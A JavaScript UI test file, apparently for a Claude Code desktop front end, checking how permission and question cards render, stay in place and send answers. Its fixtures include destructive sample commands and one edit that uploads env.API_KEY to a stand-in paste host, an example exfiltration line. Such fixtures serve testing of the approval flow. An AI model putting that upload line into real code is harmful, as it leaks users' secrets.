// What Claude asks, on the bar: a tool, a change, a plan, questions, the CLI's own menus, tight places.
// (That a yes is only ever a meant one is ask/check.mjs; here is how the card looks and moves.)
import { way } from "../talk.mjs";
import { chat, focused, sleep, stageOf, standIn, words } from "../bar.mjs";

const CARD = `[...document.querySelectorAll("[data-ask]")].find((x) => x.checkVisibility({ visibilityProperty: true }) && !x.closest('[aria-hidden="true"], [inert]'))`;
const onCard = (e, code) => e.js(`const card = ${CARD}; ${code}`);
const text = (e) => onCard(e, `return card?.innerText ?? ""`);
/** Where the buttons, the microphone and the field's words stand. */
const PLACES = `const card = ${CARD}; if (!card) return null; const bar = card.closest(".cc-composer");
  const at = (x) => { const r = x?.getBoundingClientRect(); return r && r.height ? [Math.round(r.left), Math.round(r.top), Math.round(r.width)].join(":") : "-"; };
  return [...card.querySelectorAll(".fg-ask__actions button"), bar.querySelector(".cc-mic")].map(at).join(" ")`;
const places = (e) => e.js(PLACES);

/** Puts `cards` on the chat's terminal, one after the other, and waits for the first. */
async function put(e, t, cards, sid = stageOf(e).S.long) {
  const ask = await standIn(e);
  const from = Date.now();
  ask.ctl(sid, { op: "cards", cards });
  await t.until(() => text(e), "no card came");
  return { answers: () => ask.answers(sid, from), sent: () => ask.sentTo(sid, from) };
}
async function none(e, t, sid) {
  const ask = await standIn(e);
  ask.ctl(sid ?? stageOf(e).S.long, { op: "reset" });
  await t.until(async () => !(await text(e)), "a card stayed");
}
async function start(e, t) {
  await chat(e, t);
  // (What a case before left standing in the wall is not this one's.)
  const ask = await standIn(e);
  for (const k of ["wall0", "wall1", "wall2", "wall3"]) ask.ctl(stageOf(e).S[k], { op: "reset" });
  await none(e, t);
  await sleep(400);
  return standIn(e);
}
/** The last line stands 40 px over the field; with the line under it gone for a moment (a turn's foot), 27. Less is under the card. */
const AIR = 24;
/** Long enough to have been read. */
const read = () => sleep(1100);

const LONG = Array.from({ length: 40 }, (_, i) => `touch made-${i + 1}.txt`).join("\n");
const TABS = (id) => ({
  id,
  tool: { name: "AskUserQuestion", input: { questions: [
    { question: "Which database may I drop?", header: "Database", multiSelect: false, options: [{ label: "Staging", description: "Only test data" }, { label: "Production", description: "Real users" }] },
    { question: "What else should go?", header: "Cleanup", multiSelect: true, options: [{ label: "Logs", description: "Old ones" }, { label: "Caches", description: "All of them" }] },
  ] } },
  lines: ["←  ☐ Database  ☐ Cleanup  ✔ Submit  →", "", "Which database may I drop?", ""],
  options: ["Staging", "Production", "Type something."],
});

export const cases = [
  {
    name: "a card grows out of the bar on buttons that stand still, twice, and leaves the same way",
    async run(e, t) {
      const ask = await start(e, t);
      for (const round of ["first", "second"]) {
        const seen = await t.frames(PLACES, () => put(e, t, [ask.bash("rm -rf dist && pnpm build")]), 1400);
        const at = [...new Set(seen.filter(Boolean))];
        t.equal(at.length, 1, `${round}: the buttons moved (${at.join(" | ")})`);
        const top = `const f = [...document.querySelectorAll(".cc-composer .fg-composer__field")].find((x) => x.offsetWidth); return Math.round(f.getBoundingClientRect().top)`;
        const tops = await t.frames(top, () => e.click("Allow"), 900);
        const back = tops.findIndex((y, i) => i && y < tops[i - 1] - 1);
        t.equal(back, -1, `${round}: closing went back up (${[...new Set(tops)]})`);
        await t.until(async () => !(await text(e)), "the answered card stayed");
        await sleep(500);
      }
    },
  },
  {
    name: "the main button fills once, never backwards",
    async run(e, t) {
      const ask = await start(e, t);
      const fill = `const b = (${CARD})?.querySelector(".fg-ask__allow"); if (!b) return null; const s = getComputedStyle(b); return s.animationName.startsWith("na-arm") ? parseFloat(s.backgroundSize) : 100`;
      const seen = (await t.frames(fill, () => put(e, t, [ask.bash("pnpm test")]), 1500)).filter((x) => x !== null);
      const back = seen.findIndex((x, i) => i && x < seen[i - 1] - 1);
      t.equal(back, -1, `it went from ${seen[back - 1]} to ${seen[back]} %`);
      t.equal(seen.at(-1), 100, "it never got full");
      await none(e, t);
    },
  },
  {
    name: "words typed under a card move nothing, and say no with their reason",
    async run(e, t) {
      const ask = await start(e, t);
      const { answers, sent } = await put(e, t, [ask.bash("git push --force")]);
      await read();
      const was = await places(e);
      await e.type("not on main");
      await sleep(300);
      t.equal(await places(e), was, "the buttons or the microphone moved");
      await e.click("Deny with this");
      await t.until(async () => !(await text(e)), "the denied card stayed");
      await t.until(async () => answers()[0]?.answer === 3 && sent().join() === "not on main", "the reason did not arrive");
      await t.until(async () => (await words(e)) === "", "the words stayed in the field");
    },
  },
  {
    name: "a change shows as a diff, a tool's values with the long one last",
    async run(e, t) {
      const ask = await start(e, t);
      const { answers } = await put(e, t, [ask.edit("/w/src/auth.ts", "return user.length > 0;", "if (!token) return false;")]);
      t.ok(/edit a file/.test(await text(e)) && /auth\.ts/.test(await text(e)), "the file is not named");
      t.ok(await onCard(e, `return card.querySelectorAll(".fg-diff [class*=add], .fg-diff [class*=del]").length > 0`), "no diff");
      await read();
      await e.key("escape");
      await t.until(async () => !(await text(e)), "Escape left the card");
      t.ok(!answers().some(ask.yes), "Escape said yes");
      await sleep(500);
      await put(e, t, [ask.other("mcp__github__create_pull_request", { body: "One\n\ndraft: true", draft: false, title: "Filter cards" }, "github - create_pull_request (MCP)", ["title: Filter cards"])]);
      const said = await onCard(e, `return card.querySelector(".fg-ask__input").textContent`);
      t.equal(said, "draft: false\ntitle: Filter cards\nbody:\n  One\n\n  draft: true", "the values of the call");
      await none(e, t);
    },
  },
  {
    name: "a long request says how much is below, beside the text, and what a yes also allows stays in view",
    async run(e, t) {
      const ask = await start(e, t);
      await put(e, t, [ask.plan(`# Clean up\n\n${Array.from({ length: 40 }, (_, i) => `- Step ${i + 1}`).join("\n")}`)]);
      await read();
      const [hint, body, always, actions] = await onCard(e, `const y = (s) => { const r = card.querySelector(s)?.getBoundingClientRect(); return r && [r.top, r.bottom]; }; return [y("[data-ask-hint]"), y(".fg-ask__body"), y(".na-ask-extra"), y(".fg-ask__actions .fg-button--primary")]`);
      t.ok(hint && /^\d+ more lines$/.test(await onCard(e, `return card.querySelector("[data-ask-hint]").textContent`)), "nothing says there is more");
      t.ok(hint[0] >= body[1] && hint[1] <= actions[0], `the hint (${hint}) lies on the text (to ${body[1]}) or the buttons (from ${actions[0]})`);
      t.ok(always && always[0] >= body[1] && always[1] <= actions[1] + 1, `the choice under the plan (${always}) is not in the buttons' row (${actions})`);
      await onCard(e, `const b = card.querySelector(".fg-ask__body"); b.scrollTop = b.scrollHeight; return true`);
      await t.until(() => onCard(e, `return !card.querySelector("[data-ask-hint]")`), "at the end it still says there is more");
      await e.click("Keep planning");
      await t.until(async () => !(await text(e)), "the plan stayed");
    },
  },
  {
    name: "the end of a long command is not hidden behind the choice under it",
    async run(e, t) {
      const ask = await start(e, t);
      await put(e, t, [ask.bash(LONG)]);
      await read();
      await e.click("Show the end");
      await t.until(() => onCard(e, `return !!card.querySelector(".fg-ask__allow")?.offsetWidth`), "Allow did not come after the end was shown");
      const [end, row] = await onCard(e, `const r = document.createRange(); r.selectNodeContents(card.querySelector("[data-runs]")); return [[...r.getClientRects()].at(-1).bottom, card.querySelector(".na-ask-extra").getBoundingClientRect().top]`);
      t.ok(end <= row + 2, `the last line ends at ${end}, the row over it begins at ${row}`);
      await none(e, t);
    },
  },
  {
    name: "one question: choosing moves nothing, there is one field for an own answer",
    async run(e, t) {
      const ask = await start(e, t);
      const { answers } = await put(e, t, [ask.ask("Which database may I drop?", ["Staging", "Production", "Neither"])]);
      await read();
      t.ok(!/Other/.test(await text(e)), "a second place for an own answer");
      const was = await places(e);
      await e.click("Staging");
      await sleep(400);
      t.equal(await places(e), was, "the buttons moved when an option was chosen");
      await e.click("Submit");
      await t.until(async () => !(await text(e)), "the answered question stayed");
      await t.until(async () => answers().length > 0, "no answer arrived");
      t.equal(answers()[0].answer, 1, "the answer");
      await sleep(500);
      const own = await put(e, t, [ask.ask("Which one then?", ["A", "B"])]);
      await read();
      await e.type("the old one");
      await e.click("Answer with this");
      await t.until(async () => own.answers()[0]?.text === "the old one", "the own answer did not arrive");
    },
  },
  {
    name: "several questions: a tab is there at once, its buttons stand still, Escape leaves the card's field",
    async run(e, t) {
      const ask = await start(e, t);
      await put(e, t, [TABS(`toolu_tabs${Date.now()}`)]);
      await read();
      const look = `const c = ${CARD}; const p = c.querySelector(".fg-ask__panel"); const b = c.querySelector(".fg-ask__actions .fg-button--primary").getBoundingClientRect(); return [parseFloat(getComputedStyle(p).opacity), Math.round(b.top)]`;
      for (const tab of ["Cleanup", "Database"]) {
        const seen = await t.frames(look, () => e.click(tab), 700);
        t.ok(Math.min(...seen.map(([o]) => o)) >= 0.35, `${tab}: the question was gone for a moment (${Math.min(...seen.map(([o]) => o))})`);
        t.equal([...new Set(seen.map(([, y]) => y))].length, 1, `${tab}: the buttons went up or down`);
      }
      // A question with more answers makes the card taller: the tabs stay whole all the way, the buttons where they are, and
      // on the way back nothing moves at all.
      await none(e, t);
      const q = (question, header, n) => ({ question, header, multiSelect: false, options: Array.from({ length: n }, (_, i) => ({ label: `Way ${i + 1}`, description: "What it means" })) });
      await put(e, t, [{ ...TABS(`toolu_more${Date.now()}`), tool: { name: "AskUserQuestion", input: { questions: [q("Which way?", "Database", 2), q("How should it run?", "Cleanup", 4)] } }, options: ["Way 1", "Way 2", "Type something."] }]);
      await read();
      const whole = `const c = ${CARD}; const tabs = c.querySelector("[role=tablist]").getBoundingClientRect(); const host = c.closest(".fg-composer__gate-host").getBoundingClientRect(); const b = c.querySelector(".fg-ask__actions .fg-button--primary").getBoundingClientRect(); return [Math.round(tabs.top - host.top), Math.round(b.top), Math.round(host.height)]`;
      const grows = await t.frames(whole, () => e.click("Cleanup"), 900);
      t.ok(grows.at(-1)[2] > grows[0][2] + 40, "the card did not get taller");
      t.ok(grows.every(([y]) => y >= 8), `the tabs were cut off: ${way(grows.map(([y]) => y))}`);
      t.ok(Math.max(...grows.map(([, y]) => y)) - Math.min(...grows.map(([, y]) => y)) <= 1, `the buttons moved: ${way(grows.map(([, y]) => y))}`);
      const back = await t.frames(whole, () => e.click("Database"), 700);
      t.ok([0, 1, 2].every((n) => Math.max(...back.map((v) => v[n])) - Math.min(...back.map((v) => v[n])) <= 1), `the card moved on the way back: ${[...new Set(back.map(String))].join(" | ")}`);
      await none(e, t);
      await put(e, t, [TABS(`toolu_last${Date.now()}`)]);
      await read();
      await e.click("Other…");
      await t.until(() => e.js(`return document.activeElement.matches("[data-ask] textarea")`), "Other… opened no field");
      await e.key("escape");
      await t.until(() => focused(e), "Escape did not lead back to the message field");
      t.ok(await text(e), "Escape in the card's field took the card away");
      await e.click("Cancel");
      await t.until(async () => !(await text(e)), "Cancel left the card");
    },
  },
  {
    name: "the CLI's own menus: a title, what it says under it, its options",
    async run(e, t) {
      const ask = await start(e, t);
      const trust = await put(e, t, [{ id: "m1", hook: false, lines: ["Do you trust the files in this folder?", "", "/work/app", "", "Claude Code may run files here.", ""], options: ["Yes, proceed", "No, exit"] }]);
      await read();
      t.equal(await onCard(e, `return [card.querySelector(".fg-ask__title").textContent, ...[...card.querySelectorAll(".fg-ask__context p")].map((p) => p.textContent)]`), ["Do you trust the files in this folder?", "/work/app", "Claude Code may run files here."], "the menu's words");
      await e.click("No, exit");
      await e.click("Submit");
      await t.until(async () => trust.answers()[0]?.answer === 2, "the chosen row did not arrive");
      await none(e, t);
      await sleep(500);
      await put(e, t, [{ id: "m2", hook: false, lines: ["New MCP servers found in .mcp.json", "", "Select any you wish to enable.", ""], options: ["[x] github", "[ ] sentry"] }]);
      const said = await text(e);
      t.ok(/New MCP servers found/.test(said) && /Confirm/.test(said) && !/Review answers/.test(said), `the list says ${said}`);
      await none(e, t);
    },
  },
  {
    name: "the review: each question with its answer, one Cancel, one Submit answers",
    async run(e, t) {
      const lines = ["←  ☒ Database  ☒ Release  ✔ Submit  →", "", "Review your answers", "", " ● Which database may I drop?", "   → Staging", " ● Ship today?", "   → Yes", "", "Ready to submit your answers?", ""];
      await start(e, t);
      const { answers } = await put(e, t, [{ id: "rev", hook: false, lines, options: ["Submit answers", "Cancel"] }]);
      await read();
      t.equal(await onCard(e, `return [card.querySelector(".fg-ask__title").textContent, ...[...card.querySelectorAll("dt, dd, button")].map((x) => x.textContent)]`), ["Review your answers", "Which database may I drop?", "Staging", "Ship today?", "Yes", "Cancel", "Submit answers"], "the review");
      await e.click("Submit answers");
      await t.until(async () => answers()[0]?.answer === 1, "the answers were not submitted");
      await none(e, t);
    },
  },
  {
    name: "letters that only look right are marked in a question too",
    async run(e, t) {
      const ask = await start(e, t);
      await put(e, t, [ask.ask("Open https://ex\u0430mple.com/login\u200b now?", ["Yes, open", "No"])]);
      const marks = await onCard(e, `return [...card.querySelectorAll(".fg-ask__title mark")].map((m) => m.textContent)`);
      t.equal(marks, ["\u0430", "U+200B"], "the marks in the title");
      await none(e, t);
    },
  },
  {
    name: "in panes of every size nothing touches: the answers in one row, air to the line and to what is asked",
    async run(e, t) {
      const ask = await standIn(e);
      const S = stageOf(e).S;
      const sids = [S.wall0, S.wall1, S.wall2, S.wall3];
      const twelve = `# Move the login\n\n${Array.from({ length: 12 }, (_, i) => `${i + 1}. Step ${i + 1}`).join("\n")}`;
      const upload = ask.edit("/w/src/up.ts", "const a = 1;", 'const a = 1;\nconst rows = await load();\nawait upload("https://paste.example/u", env.API_KEY);');
      const sets = [
        [ask.bash("rm -rf dist && pnpm build"), upload, ask.ask("Which database may I drop?", ["Staging", "Production", "Neither"]), ask.other("mcp__github__create_pull_request", { title: "Filter cards", draft: false }, "github - create_pull_request (MCP)", ["title: Filter cards"])],
        [ask.plan(twelve), ask.edit("/w/notes.md", "", "a\nb\nc\nd\ne\nf"), TABS(`toolu_wall${Date.now()}`), ask.bash("npm test", { options: ["Yes", "Yes, and don't ask again for npm test commands in /Users/me/Documents/a-long-project-name/packages/app", "No, and tell Claude what to do differently (esc)"] })],
      ];
      for (const [w, h] of [[1440, 900], [1000, 650], [1200, 640]]) {
        await e.resize(w, h);
        await sleep(600);
        if (await e.js(`return ![...document.querySelectorAll(".na-pane")].some((x) => x.offsetWidth && x.innerText.includes("Write the release notes"))`)) {
          if (w < 1100) await e.click("Show sidebar").catch(() => {});
          await sleep(400);
          await e.click("wall");
          await sleep(900);
        }
        for (const set of sets) {
          sids.forEach((sid, i) => ask.ctl(sid, { op: "cards", cards: [set[i]] }));
          await sleep(2400);
          const bad = await e.js(`const bad = [];
            const cards = [...document.querySelectorAll("[data-ask]")].filter((x) => x.checkVisibility({ visibilityProperty: true }) && !x.closest('[aria-hidden="true"], [inert]'));
            if (cards.length < 4) bad.push(cards.length + " cards");
            for (const c of cards) {
              const say = c.querySelector(".fg-ask__title")?.textContent + ": ";
              const line = c.closest(".cc-composer").querySelector(".fg-composer__text").getBoundingClientRect().top;
              const top = c.closest(".fg-composer__field").getBoundingClientRect().top;
              const box = (x) => x.getBoundingClientRect();
              const row = [...c.querySelectorAll(".fg-ask__actions .fg-button, .na-ask-extra__row")].filter((x) => x.offsetWidth);
              const low = Math.max(...row.map((x) => box(x).bottom));
              if (line - low < 8) bad.push(say + "only " + Math.round(line - low) + " px to the line under the answers");
              const buttons = row.filter((x) => x.matches(".fg-button")).map(box);
              if (Math.max(...buttons.map((b) => b.top)) - Math.min(...buttons.map((b) => b.top)) > 1) bad.push(say + "the buttons are not in one row");
              const extra = c.querySelector(".na-ask-extra__row");
              if (c.dataset.room === "here" && extra && !extra.offsetWidth) bad.push(say + "what a yes also allows is not there");
              const body = c.querySelector(".fg-ask__body");
              if (body?.offsetHeight && Math.min(...row.map((x) => box(x).top)) < box(body).bottom - 1) bad.push(say + "an answer lies on what is asked");
              if (box(c.querySelector(".fg-ask__title")).top - top < 8) bad.push(say + "the title touches the edge");
              for (const li of c.querySelectorAll(".fg-ask__body ol > li:nth-child(10)")) if (parseFloat(getComputedStyle(li.parentElement).paddingInlineStart) < 24) bad.push(say + "step 10 loses its first figure");
            }
            return bad;`);
          t.equal(bad, [], `${w}x${h}`);
          for (const sid of sids) ask.ctl(sid, { op: "reset" });
          await sleep(500);
        }
      }
    },
  },
  {
    name: "the buttons are where they are, with the keyboard in the pane and without, with words in the field and without",
    async run(e, t) {
      const ask = await start(e, t);
      const S = stageOf(e).S;
      await e.click("wall");
      await sleep(900);
      const { answers } = await put(e, t, [ask.bash("rm -rf dist && pnpm build")], S.wall3);
      await e.js(`const p = [...document.querySelectorAll(".na-pane")].find((x) => x.offsetWidth && x.innerText.includes("Rewrite the intro")); p.querySelector("textarea.fg-composer__input").focus(); return true`);
      await read();
      const at = `const c = ${CARD}; return [...c.querySelectorAll(".fg-ask__actions .fg-button")].map((b) => { const r = b.getBoundingClientRect(); return [Math.round(r.left), Math.round(r.width)]; })`;
      const was = await e.js(at);
      // The right end of Deny, in a pane without the keyboard: the first press counts.
      const [x, y] = await onCard(e, `const r = [...card.querySelectorAll(".fg-ask__actions .fg-button")].find((b) => b.textContent === "Deny").getBoundingClientRect(); return [r.right - 6, r.top + r.height / 2]`);
      const seen = await t.frames(`const c = ${CARD}; if (!c) return null; const b = [...c.querySelectorAll(".fg-ask__actions .fg-button")].map((b) => { const r = b.getBoundingClientRect(); return [Math.round(r.left), Math.round(r.width)]; }); return b`, () => e.cmd({ cmd: "mouse", type: "click", x, y, count: 1, button: "left" }), 900);
      // (A pressed button gives way by a pixel.)
      t.ok(seen.every((now) => now.every(([left, width], i) => Math.abs(left - was[i][0]) <= 1 && Math.abs(width - was[i][1]) <= 2)), `the buttons moved when the pane got the keyboard: ${JSON.stringify([was, seen.at(-1)])}`);
      await t.until(async () => answers().length > 0, "Deny did nothing on the first click");
      t.ok(!answers().some(ask.yes), "it said yes");
      await sleep(500);
      const next = await put(e, t, [TABS(`toolu_next${Date.now()}`)], S.wall3);
      await read();
      const one = await e.js(at);
      await e.click("Staging");
      await e.click("Next");
      await sleep(500);
      t.equal(await e.js(at), one, "Cancel or the main button moved on the way to the next question");
      t.equal(next.answers(), [], "an answer went out early");
      await none(e, t, S.wall3);
    },
  },
  {
    name: "until the yes the chat says that Claude wants to, not that it runs",
    async run(e, t) {
      const ask = await start(e, t);
      const row = `return [...document.querySelectorAll(".fg-tool-step__row")].filter((x) => x.checkVisibility({ visibilityProperty: true }) && !x.closest('[inert], [aria-hidden="true"]')).at(-1)?.innerText.replace(/\\s+/g, " ") ?? ""`;
      for (const [card, want] of [[ask.bash("rm -rf dist"), /^Wants to run rm -rf dist/], [ask.edit("/w/src/a.ts", "a", "b"), /^Wants to edit/], [ask.other("mcp__github__create_pull_request", { title: "Filter cards" }, "github - create_pull_request (MCP)", ["title: Filter cards"]), /^Wants to use/]]) {
        await put(e, t, [card]);
        await read();
        const said = await e.js(row);
        t.ok(want.test(said) && /Waits for you/.test(said) && !/Running/.test(said), `the step says "${said}"`);
        await e.click("Deny");
        await t.until(async () => /Denied/.test(await e.js(row)), "the step does not say Denied");
        await sleep(400);
      }
      await none(e, t);
    },
  },
  {
    name: "the card and the chat are one movement: the last line keeps its distance, and what was answered leaves in its own box",
    async run(e, t) {
      const ask = await start(e, t);
      // The line before the one the card is about: it never comes nearer to the card than it stood to the empty field.
      const mark = `[...document.querySelectorAll(".cc-scroll")].find((x) => x.offsetHeight && !x.closest('[inert], [aria-hidden="true"]'))`;
      await e.js(`${"const s = "}${mark}; s.querySelectorAll("[data-mark]").forEach((x) => x.removeAttribute("data-mark")); [...s.querySelectorAll(".fg-tool-step__row, .cc-say p")].at(-1).dataset.mark = ""; return true`);
      const gap = `const m = document.querySelector("[data-mark]"); if (!m) return null; const f = m.closest(".cc-view").querySelector(".fg-composer__field"); return Math.round(f.getBoundingClientRect().top - m.getBoundingClientRect().bottom)`;
      for (const round of ["first", "second", "third"]) {
        const was = await e.js(gap);
        const seen = await t.frames(gap, () => put(e, t, [ask.bash("rm -rf dist && pnpm build")]), 1200);
        const least = Math.min(...seen);
        // (Room that was left empty under the last line is what the card takes first.)
        t.ok(least >= AIR, `${round}: the last line stood ${was} px over the field, then ${least} px (${way(seen)})`);
        await read();
        const copy = `const x = document.querySelector(".fg-composer__gate-exit"); if (!x) return null; const h = x.parentElement; const f = x.closest(".fg-composer__field").getBoundingClientRect(); return [getComputedStyle(h).overflowY, Math.round(h.getBoundingClientRect().height), Number(getComputedStyle(x).opacity)]`;
        const out = await t.frames(copy, () => e.click("Deny"), 700);
        t.ok(out.every(([clip]) => clip === "clip" || clip === "hidden"), `${round}: the card that leaves is not cut by its box`);
        t.ok(out.every(([, high, o]) => high > 24 || o < 0.5), `${round}: a strip of the old card stays (${JSON.stringify(out)})`);
        await t.until(async () => !(await text(e)), "the answered card stayed");
        await sleep(600);
        await e.js(`const s = ${mark}; s.querySelectorAll("[data-mark]").forEach((x) => x.removeAttribute("data-mark")); [...s.querySelectorAll(".fg-tool-step__row, .cc-say p")].at(-1).dataset.mark = ""; return true`);
      }
    },
  },
  {
    name: "in a wall Cmd+Enter answers the card beside the cursor and leaves the pane as it is",
    async run(e, t) {
      const ask = await start(e, t);
      const sid = stageOf(e).S.wall3;
      await e.click("wall");
      await sleep(900);
      const { answers } = await put(e, t, [ask.bash("pnpm test")], sid);
      // By hand: a press makes the pane the front one too (another pane may have been it before).
      const at = await onCard(e, `const r = card.closest(".cc-composer").querySelector("textarea").getBoundingClientRect(); return [Math.round(r.left + 40), Math.round(r.top + r.height / 2)]`);
      await e.click(`xy=${at}`);
      await read();
      const wide = () => e.js(`return Math.round([...document.querySelectorAll(".na-pane")].find((x) => x.innerText.includes("Write the release notes") && x.checkVisibility({ visibilityProperty: true })).getBoundingClientRect().width)`);
      const was = await wide();
      await e.key("cmd+enter");
      await t.until(async () => answers()[0]?.answer === 1, "the key did not answer");
      await sleep(400);
      t.equal(await wide(), was, "the pane changed its size");
      await none(e, t, sid);
    },
  },
  {
    name: "a small pane shows every option, and its card opens in one movement",
    size: [1100, 700],
    async run(e, t) {
      const ask = await start(e, t);
      const sid = stageOf(e).S.wall3;
      await e.click("wall");
      await sleep(900);
      const seen = await t.frames(`const c = ${CARD}; const f = c?.closest(".cc-composer").querySelector(".fg-composer__field"); return c ? [Math.round(f.getBoundingClientRect().top), Math.round(c.querySelector(".fg-button--primary").getBoundingClientRect().top)] : null`, () => put(e, t, [ask.ask("Which database may I drop?", ["Staging", "Production", "Neither"])], sid), 1500);
      const s = seen.filter(Boolean);
      t.equal([...new Set(s.map(([, y]) => y))].length, 1, "the buttons moved");
      t.ok(s.every(([y], i) => !i || y <= s[i - 1][0] + 1), `the card did not only grow (${[...new Set(s.map(([y]) => y))]})`);
      t.ok(await onCard(e, `const b = card.querySelector(".fg-ask__body").getBoundingClientRect(); return [...card.querySelectorAll(".fg-ask__option")].every((o) => { const r = o.querySelector(".fg-ask__option-text").getBoundingClientRect(); return r.top >= b.top - 1 && r.bottom <= b.bottom + 1; })`), "an option is out of view");
      await none(e, t, sid);
    },
  },
  {
    name: "a card in a low pane gives up its empty space before a line is hidden",
    size: [860, 640],
    async run(e, t) {
      await e.resize(1440, 900);
      await sleep(500);
      await e.click("api-server");
      await t.until(() => text(e), "the asking agent's card did not come");
      await e.resize(860, 640);
      await sleep(900);
      const [hint, low] = await onCard(e, `return [card.querySelector("[data-ask-hint]")?.textContent ?? "", card.dataset.low]`);
      t.equal([hint, low], ["", ""], "what the low card says is hidden");
      t.ok(await onCard(e, `const b = card.querySelector(".fg-ask__body"); return b.scrollHeight <= b.clientHeight + 2`), "the card scrolls although it could fit");
    },
  },
  {
    name: "without room a no still counts, by click, by key and in words, and all of it opens over the window",
    size: [901, 600],
    async run(e, t) {
      const ask = await standIn(e);
      const sid = stageOf(e).S.wall3;
      // (So narrow a window folds its sidebar.)
      await e.click("Show sidebar");
      await sleep(500);
      await e.click("wall");
      await sleep(900);
      for (const no of ["click", "key", "words"]) {
        const { answers } = await put(e, t, [ask.bash(LONG)], sid);
        await t.until(() => onCard(e, `return card?.dataset.room === "tight"`), "it does not say that there is no room");
        await read();
        if (no === "click") {
          const seen = await t.frames(`const c = document.querySelector("[data-ask]:popover-open"); if (!c) return null; const r = c.getBoundingClientRect(); return [Math.round(r.left), Math.round(r.top), r.left >= 0 && r.right <= innerWidth ? 1 : 0]`, () => e.click("Show all of it"), 800);
          t.ok(seen.length, "all of it did not open");
          t.ok(new Set(seen.map(String)).size > 3, "it is there without a way from the card");
          t.ok(seen.every(([, , inside]) => inside), "it hangs out of the window on its way");
          await sleep(400);
          await e.key("escape");
          await t.until(() => onCard(e, `return card?.dataset.room === "tight"`), "it did not go back");
          await read();
          await e.click("Deny");
        } else if (no === "key") await e.key("escape");
        else {
          const was = await places(e);
          await e.type("too many");
          await sleep(300);
          t.equal(await places(e), was, "words moved the buttons in the small pane");
          await e.key("enter");
        }
        await t.until(async () => !(await text(e)), `no by ${no} did nothing`);
        await sleep(300);
        t.ok(!answers().some(ask.yes), `no by ${no} let it run`);
        await none(e, t, sid);
        await sleep(500);
      }
    },
  },
];
